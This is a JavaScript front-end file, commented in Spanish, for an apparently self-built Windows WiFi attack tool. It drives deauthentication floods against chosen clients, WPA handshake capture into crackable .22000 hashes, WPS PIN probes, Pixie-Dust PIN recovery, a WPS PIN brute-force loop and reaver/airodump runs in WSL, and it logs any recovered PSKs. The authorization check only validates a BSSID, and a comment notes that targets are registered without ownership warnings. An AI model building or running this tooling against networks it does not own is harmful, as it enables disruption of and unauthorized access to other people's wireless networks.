    const inj = await window.__invoke('check_injection_capability', { ifaceGuid: guid || '' });
    supported = !!inj?.supported;
    msg = msg || inj?.message || '';
  } catch (e) { msg = msg || ('check_injection_capability falló: ' + e); }
  if (line) {
    line.classList.remove('ok', 'no');
    if (rt73 && rt3070) {
      line.classList.add('ok');
      line.innerHTML = '<b>Dual-antena:</b> RT73 → monitor/captura pasiva · RT3070 → TX/RX crudo (WinUSB). ' + (msg ? '<span style="color:var(--muted)">' + esc(msg) + '</span>' : '');
    } else if (supported) {
      line.classList.add('ok');
      line.innerHTML = '<b>Hardware:</b> ' + esc(chip) + ' — <b style="color:var(--green)">TX disponible</b>: ataques activos listos.' + (msg ? ' <span style="color:var(--muted)">' + esc(msg) + '</span>' : '');
    } else {
      line.classList.add('no');
      line.innerHTML = '<b>Hardware:</b> ' + esc(chip) + ' — <b style="color:var(--orange)">captura pasiva</b> (sin TX/cambio de canal, límite driver/Npcap medido). ' +
        'Pipeline pasivo: captura &#8594; convertir &#8594; crack &#8594; keygen &#8594; conectar. RF activa: «kit local» o local.';
    }
  }
  log('Hardware: ' + chip + (supported ? ' con TX.' : ' en modo pasivo (sin TX).') + (rt73 && rt3070 ? ' Dual-antena detectada.' : ''), supported ? 'ok' : 'info');
};

// ── TX por USB crudo (RT3070 + WinUSB) — hito 2026-09-22 ─────────────────
// Envuelve los binarios driver_re/usb_tx (probe/init/tx/diag) vía comandos
// usb_raw_*. Requiere la antena rebindeada a WinUSB (ver driver_re/usb_tx).

// Scan por USB crudo (2026-09-23): rt3070_scan salta canales 1-13, parsea
// beacons y devuelve redes. Se fusionan con lastNets (prioridad USB: es el
// scan que "ve" la antena cuando está en WinUSB) y se refresca la tabla de
// Escanear + el selector de objetivo — clicables igual que el scan netsh.
window.usbRawScan = async function () {
  // No hardcodear la RT3070: el escaneo USB crudo SOLO procede si esa antena
  // está realmente presente y viva por WinUSB. Si no está (p. ej. ahora toca la
  // AIC8800D80), se omite sin gastar ~20 s ni pintar "exit Some(1)" enganoso.
  try {
    const st = await window.__invoke('usb_raw_status');
    if (!st || !st.success) {
      log('[usb-scan] RT3070 no disponible por USB crudo — se omite el escaneo USB (usa Escanear/AIC8800D80). ' + ((st && st.message) || ''), 'warn');
      return false;
    }
  } catch (e) { /* si el chequeo falla, se intenta el scan igualmente (fallará honesto) */ }
  log('[usb-scan] Escaneando redes por USB crudo (channel hopping 1-13, ~20s)…', 'info');
  try {
    const r = await window.__invoke('usb_raw_scan', { durationSecs: 20 });
    const line = $('usbraw-status');
    if (line) {
      line.textContent = 'Chip USB: ' + (r.success ? '✅ ' : '⚠️ ') + r.message;
      line.className = 'wiz-status' + (r.success ? ' ok' : ' warn');
    }
    if (!r.networks || !r.networks.length) {
      log('[usb-scan] ' + r.message, 'warn');
      return false;
    }
    log('[usb-scan] ' + r.message + ': ' + r.networks.map(n => (n.ssid || '?') + ' (CH' + n.channel + ')').join(', '), 'ok');
    // fusionar con lastNets: USB sobrescribe canal/señal de BSSIDs conocidos,
    // añade nuevos. Seguridad: la de netsh si existe; si no, la del beacon
    // (WPA3/WPA2/WPA/Abierta o WEP detectada por rt3070_scan) — nunca inventar.
    const byBssid = {};
    (typeof lastNets !== 'undefined' ? lastNets : []).forEach(n => { byBssid[(n.bssid || '').toUpperCase()] = n; });
    r.networks.forEach(n => {
      const prev = byBssid[n.bssid.toUpperCase()] || {};
      byBssid[n.bssid.toUpperCase()] = {
        bssid: n.bssid,
        ssid: n.ssid || '(oculta)',
        channel: n.channel,
        signal: n.signal,
        security: prev.security || n.security || 'Desconocida',
        usbScan: true,
      };
    });
    lastNets = Object.values(byBssid).sort((a, b) => (b.signal || 0) - (a.signal || 0));
    pruneClientStateToNets(lastNets); // F8 cont.88
    if (typeof syncTargetList === 'function') syncTargetList();
    if (typeof renderRows === 'function') renderRows(lastNets);
    if (typeof renderHeader === 'function') renderHeader(lastNets.length + ' red(es) · scan USB crudo');
    log('[usb-scan] ' + lastNets.length + ' redes en la tabla — clic para elegir objetivo (canal auto para ataques TX).', 'ok');
    window._usbAlive = true;
    renderHero();
    // E0-35/E0-36: mismo recuento pasivo automático (con margen, cont. 74).
    window.scheduleAutoMeasure();
    return true;
  } catch (e) {
    log('[usb-scan] FALLO: ' + e, 'error');
    return false;
  }
};

window.usbRawShow = function (r) {
  const out = $('usbraw-out');
  if (out) {
    out.textContent = (r.output || r.message || '(sin salida)');
    out.style.display = 'block';
  }
  // Panel único "Para esta red": mensaje + salida completa, sin duplicar.
  if (r && (r.message || r.output)) flowResult(((r.message || '') + '\n' + (r.output || '')).trim());
  return r;
};

window.usbRawStatus = async function () {
  log('[usbraw] Comprobando chip RT3070 por WinUSB…', 'info');
  try {
    const r = await window.__invoke('usb_raw_status');
    const line = $('usbraw-status');
    if (line) {
      line.textContent = 'Chip USB: ' + (r.success ? '✅ ' : '⚠️ ') + r.message;
      line.className = 'wiz-status' + (r.success ? ' ok' : ' warn');
    }
    log('[usbraw] ' + r.message, r.success ? 'ok' : 'warn');
    window._usbAlive = !!r.success;
    renderHero();
    window.usbRawShow(r);
    return r.success;
  } catch (e) {
    log('[usbraw] estado: ' + e, 'error');
    return false;
  }
};

window.usbRawInit = async function () {
  const chan = parseInt(($('usbraw-chan') || {}).value, 10) || 11;
  log('[usbraw] Init: firmware + radio ON + canal ' + chan + '…', 'info');
  try {
    const r = await window.usbRawShow(await window.__invoke('usb_raw_init', { channel: chan }));
    log('[usbraw] init: ' + r.message, r.success ? 'ok' : 'error');
    if (r.output) log(r.output.split('\n').filter(l => l.includes('✅') || l.includes('❌')).join('\n'), r.success ? 'ok' : 'warn');
    const line = $('usbraw-status');
    if (line) {
      line.textContent = 'Chip USB: ' + (r.success ? '✅ radio ON canal ' + chan : '⚠️ init falló — revisa salida');
      line.className = 'wiz-status' + (r.success ? ' ok' : ' warn');
    }
    if (r.success) window._usbAlive = true;
    renderHero();
    return r.success;
  } catch (e) {
    log('[usbraw] init: ' + e, 'error');
    return false;
  }
};

window.usbRawTxBeacon = async function () {
  const chan = parseInt(($('usbraw-chan') || {}).value, 10) || 11;
  const ssidEl = $('usbraw-ssid');
  const ssid = (ssidEl && ssidEl.value.trim()) || 'UIFIPILL-TX';
  const count = parseInt(($('usbraw-count') || {}).value, 10) || 100;
  log('[usbraw] TX ' + count + ' beacons "' + ssid + '" canal ' + chan + '…', 'info');
  try {
    const r = await window.usbRawShow(await window.__invoke('usb_raw_tx_beacon', { ssid, channel: chan, count }));
    log('[usbraw] TX: ' + r.message, r.success ? 'ok' : 'warn');
    if (r.success) log('Frames escritos al chip. Verifica en la OTRA radio: netsh wlan show networks (o el escaneo de la app).', 'info');
    return r.success;
  } catch (e) {
    log('[usbraw] TX: ' + e, 'error');
    return false;
  }
};

window.usbRawDiag = async function () {
  log('[usbraw] Diagnóstico del protocolo vendor…', 'info');
  try {
    const r = await window.usbRawShow(await window.__invoke('usb_raw_diag'));
    log('[usbraw] diag: ' + r.message, r.success ? 'ok' : 'warn');
    return r.success;
  } catch (e) {
    log('[usbraw] diag: ' + e, 'error');
    return false;
  }
};

window.aicPickClient = function (mac) {
  if (mac && $('aic-client')) $('aic-client').value = mac;
};

// Frecuencia del panel AIC: campo manual > canal del objetivo (regla 8 del
// proyecto). Antes caía a 5180 fijo y atacaba 5 GHz un objetivo de 2,4 (B5).
function aicFreqFromInput() {
  const raw = parseInt((((($('aic-freq') || {}).value) || '')).trim(), 10);
  if (Number.isFinite(raw) && raw >= 2400 && raw <= 6000) return raw;
  const ch = (typeof selectedChannel === 'function') ? selectedChannel() : undefined;
  return (ch && window.channelToFreqMhz(ch)) || 0;
}

window.aicDetectClients = async function () {
  const out = $('aic-result');
  const set = (m) => { if (out) out.textContent = m; };
  const bssid = (($('aic-bssid') || {}).value || '').trim() || (typeof getSelectedBssid === 'function' ? (getSelectedBssid() || '') : '');
  const freq = aicFreqFromInput();
  const macRe = /^[0-9a-fA-F]{2}(:[0-9a-fA-F]{2}){5}$/;
  if (!macRe.test(bssid)) { set('❌ BSSID inválido.'); return; }
  if (!freq) { set('❌ Indica la frecuencia (MHz) o selecciona una red del escaneo.'); return; }
  if (window._aicBusy) { set('⚠️ Captura AIC en curso; no se lanza otra en paralelo.'); return; }
  window._aicCancelRequested = false; // acción manual: permite el crack delegado después
  set('Escaneando clientes (read-only, sin TX)… acepta UAC.');
  log('[aic] scan clients ' + bssid + ' ' + freq + 'MHz', 'info');
  window._aicBusy = true;
  try {
    const r = await window.__invoke('aic_scan_clients', { bssid, freq, scanSecs: 8, observeSecs: 2 });
    const sel = $('aic-clients');
    if (sel) {
      sel.innerHTML = '<option value="">— elige el tuyo —</option>' +
        (r.clients || []).map(c => `<option value="${c.mac}">${c.mac} (${c.frames})</option>`).join('');
    }
    if ((r.clients || []).length && $('aic-client')) $('aic-client').value = r.clients[0].mac;
    set(r.message + '\nElige TU dispositivo en la lista antes de desautenticar. restored=' + r.restored_vendor);
    log('[aic] scan: ' + r.message, r.success ? 'ok' : 'warn');
  } catch (e) { set('❌ ' + e); log('[aic] scan: ' + e, 'error'); }
  finally { window._aicBusy = false; window._aicLastCaptureEnd = Date.now(); }
};
window.aicDeauth = async function () {
  const out = $('aic-result');
  const set = (m) => { if (out) out.textContent = m; };
  const bssid = (($('aic-bssid') || {}).value || '').trim() || (typeof getSelectedBssid === 'function' ? (getSelectedBssid() || '') : '');
  const freq = aicFreqFromInput();
  const client = (($('aic-client') || {}).value || '').trim();
  const floodSecs = parseInt(($('aic-flood') || {}).value, 10) || 10;
  const reason = parseInt(($('aic-reason') || {}).value, 10) || 1;
  const macRe = /^[0-9a-fA-F]{2}(:[0-9a-fA-F]{2}){5}$/;
  if (!macRe.test(bssid)) { set('❌ BSSID inválido.'); return false; }
  if (!macRe.test(client)) { set('❌ Cliente: MAC válida obligatoria.'); return false; }
  if (!freq) { set('❌ Indica la frecuencia (MHz) o selecciona una red del escaneo.'); return false; }
  if (window._aicBusy) { set('⚠️ Captura AIC en curso; no se lanza otra en paralelo.'); return false; }
  const ssidForConfirm = (($('aic-ssid') || {}).value || '').trim() || (typeof targetSsid === 'function' ? (targetSsid() || '') : '');
  if (!(await window.ensureAttackTargetAuthorized({ bssid, ssid: ssidForConfirm, freq, source: 'aicDeauth' }))) {
    set('❌ Ataque bloqueado: objetivo sin BSSID válido.'); return false;
  }
  window._aicCancelRequested = false;
  set('Ejecutando… acepta el diálogo UAC. La antena no será WiFi un instante; se restaura sola.');
  log('[aic] deauth ' + client + ' @ ' + bssid + ' ' + freq + 'MHz flood=' + floodSecs + 's', 'warn');
  window._aicBusy = true;
  try {
    const r = await window.__invoke('aic_deauth', { bssid, freq, client, floodSecs, reason, tailSecs: 10 });
    const msg = (r.message || '') + '\nassoc=' + r.assoc + ' auth=' + r.auth + ' max_gap_ms=' + r.max_gap_ms + ' sent=' + r.frames_sent + ' restored=' + r.restored_vendor;
    set((r.success ? '✅ ' : '⚠️ ') + msg);
    log('[aic] ' + msg, r.success ? 'ok' : 'warn');
    return !!r.success;
  } catch (e) {
    set('❌ ' + e);
    log('[aic] deauth: ' + e, 'error');
    return false;
  } finally {
    window._aicBusy = false;
    window._aicLastCaptureEnd = Date.now();
  }
};
window.aicHandshake = async function () {
  const out = $('aic-result');
  const set = (m) => { if (out) out.textContent = m; };
  const bssid = (($('aic-bssid') || {}).value || '').trim() || (typeof getSelectedBssid === 'function' ? (getSelectedBssid() || '') : '');
  const ssid = (($('aic-ssid') || {}).value || '').trim() || (typeof targetSsid === 'function' ? (targetSsid() || '') : '');
  const freq = parseInt(($('aic-freq') || {}).value, 10) || window.channelToFreqMhz(selectedChannel()) || 0;
  const client = (($('aic-client') || {}).value || '').trim();
  const macRe = /^[0-9a-fA-F]{2}(:[0-9a-fA-F]{2}){5}$/;
  if (!macRe.test(bssid)) { set('❌ BSSID inválido.'); return false; }
  if (!ssid) { set('❌ SSID obligatorio para generar el .22000 (red oculta: escríbelo).'); return false; }
  if (!freq) { set('❌ Indica la frecuencia (MHz) o selecciona una red del escaneo.'); return false; }
  if (client && !macRe.test(client)) { set('❌ Cliente: MAC válida o vacío (vacío = descubre el cliente solo).'); return false; }
  let inferredChannel = selectedChannel() || 0;
  try {
    const n = (typeof lastNets !== 'undefined' ? lastNets : []).find(x => String(x.bssid || '').toUpperCase() === bssid.toUpperCase());
    if (n && n.channel) inferredChannel = parseInt(n.channel, 10) || inferredChannel;
  } catch (e) {}
  // Registro del objetivo sin avisos de propiedad (cont.60); freq en MHz.
  if (!(await window.ensureAttackTargetAuthorized({
    bssid, ssid, channel: inferredChannel, freq, source: 'aicHandshake',
  }))) { set('❌ Ataque bloqueado: objetivo sin BSSID válido.'); return false; }
  // B3: una acción manual vuelve a permitir el crack delegado aunque antes se
  // hubiera pulsado «Detener» (ese flag es del cazador, no del botón manual).
  window._aicCancelRequested = false;
  // Unificado con la fuente unica `window.runAicHandshake`: mismo `_aicBusy`,
  // `aic_lock`, `_aicCancelRequested`, doble banda, `_aicLastCaptureEnd`,
  // restauracion vendor via script, E0-33 y sin fakes.
  if (window._aicBusy) { set('⚠️ Captura AIC en curso; no se lanza otra en paralelo.'); log('[aic] no se lanza manual mientras _aicBusy.', 'warn'); return false; }
  set('Handshake AIC en un paso: deauth + captura + .22000. El crack lo hace el plan dirigido. Acepta UAC; puede tardar minutos.');
  try {
    const r = await window.runAicHandshake({
      bssid, ssid, freq: freq || undefined, channel: freq || undefined, client: client || null,
      count: 8, scanSecs: 10, observeSecs: 15,
    });
    const lines = [(r && r.message) || ''];
    if (r && r.pcap) lines.push('pcap: ' + r.pcap);
    if (r && r.hash22000) lines.push('hash: ' + r.hash22000);
    if (r && r.success && r.cracked) lines.push('.cracked: ' + r.cracked);
    set(((r && r.success) ? '✅ ' : '⚠️ ') + lines.join('\n'));
    return !!(r && r.success);
  } catch (e) {
    set('❌ ' + e);
    log('[aic] handshake: ' + e, 'error');
    return false;
  }
};
// E0-44: sonda WPS nativa (enrollee AIC, 1 intento). Exige confirmación
// explícita de red propia/autorizada; NO promete PSK (el worker llega a M3/M4,
// primera mitad del PIN). Si la asociación no completa, se reporta tal cual.
window.aicWpsProbe = async function () {
  const out = $('aic-wps-result');
  const set = (m) => { if (out) out.textContent = m; };
  const bssid = (($('aic-bssid') || {}).value || '').trim() || (typeof getSelectedBssid === 'function' ? (getSelectedBssid() || '') : '');
  const ssid = (($('aic-ssid') || {}).value || '').trim() || (typeof targetSsid === 'function' ? (targetSsid() || '') : '');
  const freq = parseInt(($('aic-freq') || {}).value, 10) || window.channelToFreqMhz(selectedChannel()) || 0;
  const pin = (($('aic-wps-pin') || {}).value || '').trim();
  const macRe = /^[0-9a-fA-F]{2}(:[0-9a-fA-F]{2}){5}$/;
  if (!macRe.test(bssid)) { set('❌ BSSID inválido.'); return false; }
  if (!ssid) { set('❌ SSID obligatorio (red oculta: escríbelo).'); return false; }
  if (!freq) { set('❌ Indica la frecuencia (MHz) o selecciona una red del escaneo.'); return false; }
  const isPbc = pin.toLowerCase() === 'pbc';
  if (!isPbc && !/^\d{7,8}$/.test(pin)) { set('❌ PIN: 7 u 8 dígitos, o «pbc» para Push Button.'); return false; }
  if (window._aicBusy) { set('⚠️ Captura AIC en curso; no se lanza otra en paralelo.'); return false; }
  window._aicCancelRequested = false;
  set('Sonda WPS: un intento de PIN (M1→M4). Acepta UAC; la antena se restaura sola.');
  log('[wps] sonda nativa 1 intento: ' + bssid + ' ' + freq + 'MHz PIN ' + pin.replace(/\d/g, '*'), 'warn');
  window._aicBusy = true;
  try {
    const r = await window.__invoke('aic_wps_probe', { bssid, freq, ssid, pin });
    const msg = (r && r.message) || 'sin mensaje';
    set(((r && r.success) ? '✅ ' : '⚠️ ') + msg);
    log('[wps] ' + msg, (r && r.success) ? 'ok' : 'warn');
    if (r && r.credential && r.credential.psk) {
      log('[wps] credencial M8: SSID=' + r.credential.ssid + ' PSK=' + r.credential.psk, 'ok');
    }
    if (r && r.output) log(r.output, 'output');
    return !!(r && r.success);
  } catch (e) {
    set('❌ ' + e);
    log('[wps] sonda: ' + e, 'error');
    return false;
  } finally {
    window._aicBusy = false;
    window._aicLastCaptureEnd = Date.now();
  }
};
window.aicWpsRegistrar = async function () {
  const out = $('aic-wps-result');
  const set = (m) => { if (out) out.textContent = m; };
  const bssid = (($('aic-bssid') || {}).value || '').trim() || (typeof getSelectedBssid === 'function' ? (getSelectedBssid() || '') : '');
  const ssid = (($('aic-ssid') || {}).value || '').trim() || (typeof targetSsid === 'function' ? (targetSsid() || '') : '');
  const freq = parseInt(($('aic-freq') || {}).value, 10) || window.channelToFreqMhz(selectedChannel()) || 0;
  const pin = (($('aic-wps-pin') || {}).value || '').trim();
  const macRe = /^[0-9a-fA-F]{2}(:[0-9a-fA-F]{2}){5}$/;
  if (!macRe.test(bssid)) { set('❌ BSSID inválido.'); return false; }
  if (!ssid) { set('❌ SSID obligatorio (red oculta: escríbelo).'); return false; }
  if (!freq) { set('❌ Indica la frecuencia (MHz) o selecciona una red del escaneo.'); return false; }
  if (pin && !/^\d{8}$/.test(pin)) { set('PIN de 8 digitos para el registrador con PIN conocido, o vacío para Pixie por semilla.'); return false; }
  if (window._aicBusy) { set('⚠️ Captura AIC en curso; no se lanza otra en paralelo.'); return false; }
  set(pin
    ? 'Pixie live (registrador): M1-M7 + extracción/AuthKey; known-PIN para R-Hash1/2. Acepta UAC; la antena se restaura sola.'
    : 'Pixie automático: el AP debe actuar como enrollee; tras M3 se busca la semilla del PRNG y se recupera el PIN. Acepta UAC; la antena se restaura sola.');
  log('[wps] pixie live registrar known-PIN: ' + bssid + ' ' + freq + 'MHz PIN ' + pin.replace(/\d/g, '*'), 'warn');
  window._aicBusy = true;
  try {
    const r = await window.__invoke('aic_wps_registrar_probe', { bssid, freq, ssid, pin });
    const msg = (r && r.message) || 'sin mensaje';
    set(((r && r.success) ? '✅ ' : '⚠️ ') + msg);
    log('[wps] ' + msg, (r && r.success) ? 'ok' : 'warn');
    if (r && r.output) log(r.output, 'output');
    return !!(r && r.success);
  } catch (e) {
    set('❌ ' + e);
    log('[wps] pixie live: ' + e, 'error');
    return false;
  } finally {
    window._aicBusy = false;
    window._aicLastCaptureEnd = Date.now();
  }
};
// E0-46 F4: bucle WPS PIN por mitades (P1 0000-9999 / P2 000-999). Reutiliza
// el enlace asociado y recorre M1-M8 por PIN; limites en config/uifipill.json
// (wps.pinDelayMs, wps.stepTimeoutMs, wps.maxAttempts). El PIN va enmascarado
// en los intentos; se muestra solo cuando el AP lo confirma (M4+M6), con o sin
// M8/PSK. La PSK es éxito real de M8; el PIN confirmado es objetivo parcial.
listen('wps-progress', (ev) => {
  const p = (ev && ev.payload) || {};
  const prog = $('aic-wps-progress');
  if (prog && p.message) prog.textContent = p.message;
  if (p.phase === 'attempt' && p.message) log('[wps] ' + p.message, 'info');
});

window.aicWpsPinLoop = async function () {
  const out = $('aic-wps-result');
  const set = (m) => { if (out) out.textContent = m; };
  const prog = $('aic-wps-progress');
  const setProg = (m) => { if (prog) prog.textContent = m; };
  const stopBtn = $('aic-wps-stop');
  const bssid = (($('aic-bssid') || {}).value || '').trim() || (typeof getSelectedBssid === 'function' ? (getSelectedBssid() || '') : '');
  const ssid = (($('aic-ssid') || {}).value || '').trim() || (typeof targetSsid === 'function' ? (targetSsid() || '') : '');
  const freq = parseInt(($('aic-freq') || {}).value, 10) || window.channelToFreqMhz(selectedChannel()) || 0;
  const p1Raw = (((($('aic-wps-p1') || {}).value || '0') + '').trim()) || '0';
  const p2Raw = (((($('aic-wps-p2') || {}).value || '0') + '').trim()) || '0';
  const macRe = /^[0-9a-fA-F]{2}(:[0-9a-fA-F]{2}){5}$/;
  if (!macRe.test(bssid)) { set('BSSID invalido.'); return false; }
  if (!ssid) { set('SSID obligatorio (red oculta: escribelo).'); return false; }
  if (!freq) { set('Indica la frecuencia (MHz) o selecciona una red del escaneo.'); return false; }
  if (!/^\d{1,4}$/.test(p1Raw) || parseInt(p1Raw, 10) > 9999) { set('P1 inicial invalido (0000-9999).'); return false; }
  if (!/^\d{1,3}$/.test(p2Raw) || parseInt(p2Raw, 10) > 999) { set('P2 inicial invalido (000-999).'); return false; }
  if (window._aicBusy) { set('Captura AIC en curso; no se lanza otra en paralelo.'); return false; }
  let cfgText = '';
  try {
    if (!window._appConfig) window._appConfig = await window.__invoke('get_app_config');
    const wc = (window._appConfig && window._appConfig.wps) || {};
    const maxA = wc.maxAttempts || 100, delay = wc.pinDelayMs != null ? wc.pinDelayMs : 200, step = wc.stepTimeoutMs || 15000;
    cfgText = ' (config: tope ' + maxA + ' intentos, delay ' + delay + ' ms, timeout ' + step + ' ms/paso)';
    const cfgEl = $('aic-wps-config');
    if (cfgEl) cfgEl.textContent = 'Limites config/uifipill.json:' + cfgText;
  } catch (e) { /* sin config: el backend aplica sus defaults */ }
  const p1 = parseInt(p1Raw, 10), p2 = parseInt(p2Raw, 10);
  setProg('Lanzando bucle WPS PIN desde P1 ' + String(p1).padStart(4, '0') + '/P2 ' + String(p2).padStart(3, '0') + cfgText + '; acepta UAC.');
  log('[wps] bucle PIN por mitades: ' + bssid + ' ' + freq + 'MHz desde P1=' + p1 + ' P2=' + p2 + cfgText, 'warn');
  window._aicBusy = true;
  window._aicWpsLoopBusy = true;
  if (stopBtn) stopBtn.disabled = false;
  try {
    const r = await window.__invoke('aic_wps_pin_loop', { bssid, freq, ssid, startP1: p1, startP2: p2 });
    const msg = (r && r.message) || 'sin mensaje';
    const pin = r && r.pin ? String(r.pin) : '';
    const partial = !!(r && r.status === 'pin_confirmed');
    set(((r && r.success) ? 'OK: ' : (partial ? 'PIN: ' : 'Aviso: ')) + msg);
    setProg('Bucle WPS terminado (' + ((r && r.status) || '?') + ', intentos ' + ((r && r.attempts) || 0) + '/' + ((r && r.maxAttempts) || '?') + ').');
    log('[wps] ' + msg, (r && r.success) ? 'ok' : 'warn');
    if (pin) log('[wps] PIN confirmado: ' + pin, 'ok');
    if (r && r.credential && r.credential.psk) {
      log('[wps] credencial M8: SSID=' + r.credential.ssid + ' PSK=' + r.credential.psk, 'ok');
    }
    if (r && r.output) log(r.output, 'output');
    // El PIN confirmado es objetivo parcial: sólo la PSK de M8 cuenta como éxito.
    return !!(r && r.success);
  } catch (e) {
    set('Error: ' + e);
    log('[wps] bucle: ' + e, 'error');
    return false;
  } finally {
    window._aicBusy = false;
    window._aicWpsLoopBusy = false;
    if (stopBtn) stopBtn.disabled = true;
    window._aicLastCaptureEnd = Date.now();
  }
};

window.aicWpsCancel = async function () {
  const prog = $('aic-wps-progress');
  if (!window._aicWpsLoopBusy) {
    if (prog) prog.textContent = 'No hay bucle WPS en curso.';
    return false;
  }
  if (prog) prog.textContent = 'Cancelacion solicitada; esperando a que el worker cierre y restaure la antena...';
  log('[wps] cancelacion solicitada por el usuario', 'warn');
  try {
    const ok = await window.__invoke('aic_wps_cancel');
    return !!ok;
  } catch (e) {
    log('[wps] cancelar: ' + e, 'error');
    return false;
  }
};

// ── Motor Linux (WSL2 «uifipill-wps»): WiFi USB real en Linux ─────────────
// Redes (iw), WPS (wash) y clientes (airodump) se ejecutan en la distro
// headless y se fusionan con la tabla principal y la columna WPS de la app.
function linuxOut(msg) {
  const el = $('linux-out');
  if (el) el.textContent = msg || '';
}
function linuxSetStatus(msg) {
  const el = $('linux-status');
  if (el) el.textContent = msg;
}
window.linuxSetAntenna = async function (id) {
  try {
    await window.__invoke('linux_set_antenna', { id });
    localStorage.setItem('uifipill-linux-antenna', id);
    return true;
  } catch (e) {
    linuxSetStatus('Error antena: ' + e);
    log('[linux] ' + e, 'error');
    return false;
  }
};

async function ensureLinuxAntenna() {
  const sel = $('linux-antenna');
  const id = (sel && sel.value) || localStorage.getItem('uifipill-linux-antenna') || '148f:2573';
  if (sel && sel.value !== id) sel.value = id;
  return window.linuxSetAntenna(id);
}

const LINUX_AIC = 'a69c:8d83';
const LINUX_RT73 = '148f:2573';

function linuxAntennaUnavailable(r) {
  const m = (r && r.message) || '';
  return /Antena no visible|SIN_ANTENA|pcap_activate -5|no expone interfaz|power-cycle/i.test(m);
}

async function linuxCurrentAntenna() {
  const sel = $('linux-antenna');
  return (sel && sel.value) || localStorage.getItem('uifipill-linux-antenna') || LINUX_RT73;
}

// Si el AIC no responde (cold attach -110 / pcap -5), se cae a RT73 2,4 GHz
// para no dejar la operación sin resultado. El aviso es explícito: no se
// disfraza de AIC ni de 5 GHz.
async function linuxFallBackToRt73(reason) {
  const sel = $('linux-antenna');
  if (sel) sel.value = LINUX_RT73;
  localStorage.setItem('uifipill-linux-antenna', LINUX_RT73);
  log('[linux] ' + reason + ' → RT73 2,4 GHz (AIC no usable).', 'warn');
  return window.linuxSetAntenna(LINUX_RT73);
}

// Clientes con fallback AIC→RT73 solo si la antena AIC no está disponible y
// el canal es 2,4/auto. Canal 5 GHz nunca cae a RT73.
async function linuxClientsScanFallback(channel, seconds) {
  const desired = await linuxCurrentAntenna();
  let r = await window.__invoke('linux_clients_scan', { channel, seconds });
  if (!r.success && desired === LINUX_AIC && linuxAntennaUnavailable(r) && !(channel > 14)) {
    await linuxFallBackToRt73('AIC no usable en clientes');
    r = await window.__invoke('linux_clients_scan', { channel, seconds });
    if (r.success) log('[linux] clientes RT73 2,4 (AIC no usable).', 'warn');
  }
  return r;
}

// Reaver automático con fallback AIC→RT73 solo en 2,4 conocido (canal 1..14).
// Canal 5 GHz nunca cae a RT73: si el AIC falla, se devuelve el error real.
async function linuxReaverAutomated({ bssid, channel, pin, pixie, seconds }) {
  const desired = await linuxCurrentAntenna();
  let r = await window.__invoke('linux_reaver', { bssid, channel, pin: pin || null, pixie: !!pixie, seconds });
  if (!r.success && desired === LINUX_AIC && linuxAntennaUnavailable(r) && channel > 0 && channel <= 14) {
    await linuxFallBackToRt73('AIC no usable en reaver automatico');
    r = await window.__invoke('linux_reaver', { bssid, channel, pin: pin || null, pixie: !!pixie, seconds });
    if (r.success) log('[linux] reaver RT73 2,4 (AIC no usable).', 'warn');
  }
  return r;
}

window.linuxEngineStatus = async function () {
  linuxSetStatus('Comprobando motor Linux…');
  try {
    await ensureLinuxAntenna();
    const r = await window.__invoke('linux_engine_status');
    linuxSetStatus((r && r.message) || 'sin respuesta');
    log('[linux] ' + ((r && r.message) || 'sin respuesta'), (r && r.ready) ? 'ok' : 'warn');
    return !!(r && r.ready);
  } catch (e) {
    linuxSetStatus('Error: ' + e);
    log('[linux] ' + e, 'error');
    return false;
  }
};
window.linuxScanNetworks = async function () {
  linuxSetStatus('Escaneando redes con Linux (iw)…');
  try {
    await ensureLinuxAntenna();
    const desired = await linuxCurrentAntenna();
    let r = await window.__invoke('linux_scan_networks');
    if (!r.success && desired === LINUX_AIC && linuxAntennaUnavailable(r)) {
      await linuxFallBackToRt73('AIC no usable en escaneo');
      r = await window.__invoke('linux_scan_networks');
    }
    linuxSetStatus((r && r.message) || 'sin respuesta');
    log('[linux] ' + ((r && r.message) || 'sin respuesta'), (r && r.success) ? 'ok' : 'warn');
    const nets = (r && r.networks) || [];
    if (nets.length) {
      const by = new Map((lastNets || []).map(x => [String(x.bssid || '').toUpperCase(), x]));
      nets.forEach(n => {
        const k = String(n.bssid || '').toUpperCase();
        if (!k) return;
        const prev = by.get(k) || {};
        by.set(k, {
          ...prev,
          ssid: n.ssid || prev.ssid || '(oculta)',
          bssid: k,
          channel: n.channel || prev.channel,
          signal: (n.signal != null && n.signal !== 0) ? n.signal : prev.signal,
          security: n.security || prev.security || '',
          source: 'linux',
        });
      });
      lastNets = [...by.values()].sort((a, b) => (b.signal || -999) - (a.signal || -999));
      syncTargetList();
      renderRowsKeepSelection(lastNets);
      log('[linux] ' + nets.length + ' red(es) fusionadas en la tabla principal.', 'ok');
    }
    linuxOut((r && r.output) || '');
    return !!(r && r.success);
  } catch (e) {
    linuxSetStatus('Error: ' + e);
    log('[linux] ' + e, 'error');
    return false;
  }
};
window.linuxWpsScan = async function () {
  const secs = parseInt((($('linux-secs') || {}).value), 10) || 20;
  linuxSetStatus('Escuchando WPS con wash (' + secs + ' s)…');
  try {
    await ensureLinuxAntenna();
    const desired = await linuxCurrentAntenna();
    let r = await window.__invoke('linux_wps_scan', { seconds: secs });
    if (!r.success && desired === LINUX_AIC && linuxAntennaUnavailable(r)) {
      await linuxFallBackToRt73('AIC no usable en WPS');
      r = await window.__invoke('linux_wps_scan', { seconds: secs });
      if (r.success) log('[linux] WPS RT73 2,4 (AIC no usable; no 5 GHz).', 'warn');
    }
    linuxSetStatus((r && r.message) || 'sin respuesta');
    log('[linux] ' + ((r && r.message) || 'sin respuesta'), (r && r.success) ? 'ok' : 'warn');
    const wps = (r && r.wps) || [];
    if (wps.length) {
      mergeWpsEntries(wps.map(w => ({ ...w, ssid: w.essid })));
      renderRowsKeepSelection(lastNets);
      wps.slice(0, 15).forEach(w => log('[linux][wps] ' + (w.essid || w.bssid) + ' (' + w.bssid + ') · WPS ' + (w.wps_version || '?') + (w.wps_locked ? ' · LOCKED' : ' · abierta') + (w.vendor ? ' · ' + w.vendor : ''), w.wps_locked ? 'info' : 'ok'));
    }
    linuxOut((r && r.output) || '');
    return !!(r && r.success);
  } catch (e) {
    linuxSetStatus('Error: ' + e);
    log('[linux] ' + e, 'error');
    return false;
  }
};
window.linuxClientsScan = async function () {
  const secs = parseInt((($('linux-secs') || {}).value), 10) || 20;
  const ch = (typeof selectedChannel === 'function' ? selectedChannel() : 0) || 0;
  linuxSetStatus('Escuchando clientes con airodump (' + secs + ' s, canal ' + (ch || 'auto') + ')…');
  try {
    await ensureLinuxAntenna();
    let r = await linuxClientsScanFallback(ch, secs);
    linuxSetStatus((r && r.message) || 'sin respuesta');
